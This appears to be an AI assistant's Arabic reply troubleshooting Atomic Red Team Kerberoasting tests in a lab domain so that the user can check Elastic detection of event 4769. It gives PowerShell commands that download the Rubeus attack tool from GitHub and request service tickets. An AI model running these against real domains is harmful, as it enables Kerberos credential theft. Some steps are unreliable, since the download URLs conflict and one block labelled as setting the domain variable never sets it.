الآن الصورة أوضحت السببين بدقة:

### 1. `%USERDNSDOMAIN%` فارغ
- `$env:USERDOMAIN` = `CLIENT01` (وهذا هو اسم الجهاز، وليس الدومين).
- `$env:USERDNSDOMAIN` **فارغ تماماً**.
- هذا يفسر لماذا فشل الاختبار رقم 5 (PowerShell) في الاتصال بـ LDAP.

**الحل:** تعيين المتغير يدوياً في الجلسة:
```powershell

# فرض TLS 1.2 (حل مشكلة فشل التنزيل)
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# إنشاء المجلد
New-Item -ItemType Directory -Force -Path "C:\AtomicRedTeam\ExternalPayloads" | Out-Null

# تنزيل Rubeus (استخدام رابط في اختبار Atomic)
Invoke-WebRequest -Uri "https://github.com/morgansec/Rubeus/raw/de21c6607e9a07182a2d2eea20bb67a22d3fbf95/Rubeus/bin/Debug/Rubeus45.exe" -OutFile "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe" -UseBasicParsing

# التحقق
Test-Path "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe"

Invoke-AtomicTest T1558.003 -TestNumbers 2 -TimeoutSeconds 300
```
ثم إعادة اختبار Test 5:
```powershell
Invoke-AtomicTest T1558.003 -TestNumbers 5 -TimeoutSeconds 300
```

### 2. اختبار Rubeus (Test 2) فشل لأن Rubeus غير موجود
الرسالة:
```
'C:\AtomicRedTeam\atomics\..\ExternalPayloads\rubeus.exe' is not recognized
```
هذا يعني أن Atomic Red Team يتوقع وجود `rubeus.exe` في مجلد `ExternalPayloads`، لكنه غير موجود. هذا **فشل في المتطلبات الأساسية** (الملف الخارجي ناقص)، وليس حظراً من الديفندر.

**الحل:** تحميل Rubeus إلى المجلد الصحيح:
```powershell
# إنشاء المجلد إذا لم يكن موجوداً
New-Item -ItemType Directory -Force -Path "C:\AtomicRedTeam\ExternalPayloads" | Out-Null

# تحميل Rubeus (نسخة 64-bit)
Invoke-WebRequest -Uri "https://github.com/rubeus-ghostpack/Rubeus/raw/master/Rubeus.exe" -OutFile "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe"

# التحقق
Test-Path "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe"
```
ثم إعادة Test 2:
```powershell
Invoke-AtomicTest T1558.003 -TestNumbers 2 -TimeoutSeconds 300
```

### 3. اختبار WinPwn (Test 6) حظره الديفندر
الرسالة:
```
This script contains malicious content and has been blocked by your antivirus software.
```
هذا **حظر حقيقي من Microsoft Defender** (وهو دليل صحيح على الحماية، لكنه ليس نجاحاً للهجوم). لا نحتاج لتجاوزه — سنستخدم Rubeus بدلاً منه.

### 4. اختبار Test 5 بعد تعيين `USERDNSDOMAIN`
هذا هو الأهم. بعد تعيين المتغير، يجب أن يتصل الاختبار بـ LDAP ويطلب التذاكر. إذا نجح، ستظهر رسائل مثل:
```
[*] Requesting ticket for SPN: ...
```
والتقط سكرين شوت.

---

### الخلاصة (نفذ بالترتيب):

```powershell
# 1. تعيين الدومين
$env:USERDNSDOMAIN = "spr320.test"

# 2. إعادة Test 5 (PowerShell Kerberoasting)
Invoke-AtomicTest T1558.003 -TestNumbers 5 -TimeoutSeconds 300

# 3. تحميل Rubeus
New-Item -ItemType Directory -Force -Path "C:\AtomicRedTeam\ExternalPayloads" | Out-Null
Invoke-WebRequest -Uri "https://github.com/rubeus-ghostpack/Rubeus/raw/master/Rubeus.exe" -OutFile "C:\AtomicRedTeam\ExternalPayloads\rubeus.exe"

# 4. إعادة Test 2 (Rubeus Kerberoasting)
Invoke-AtomicTest T1558.003 -TestNumbers 2 -TimeoutSeconds 300
```

**📸 التقط سكرين شوت لكل خطوة.** إذا نجح Test 5 أو Test 2، سنبحث في Elastic عن `event.code : 4769` في النافذة الزمنية الدقيقة.
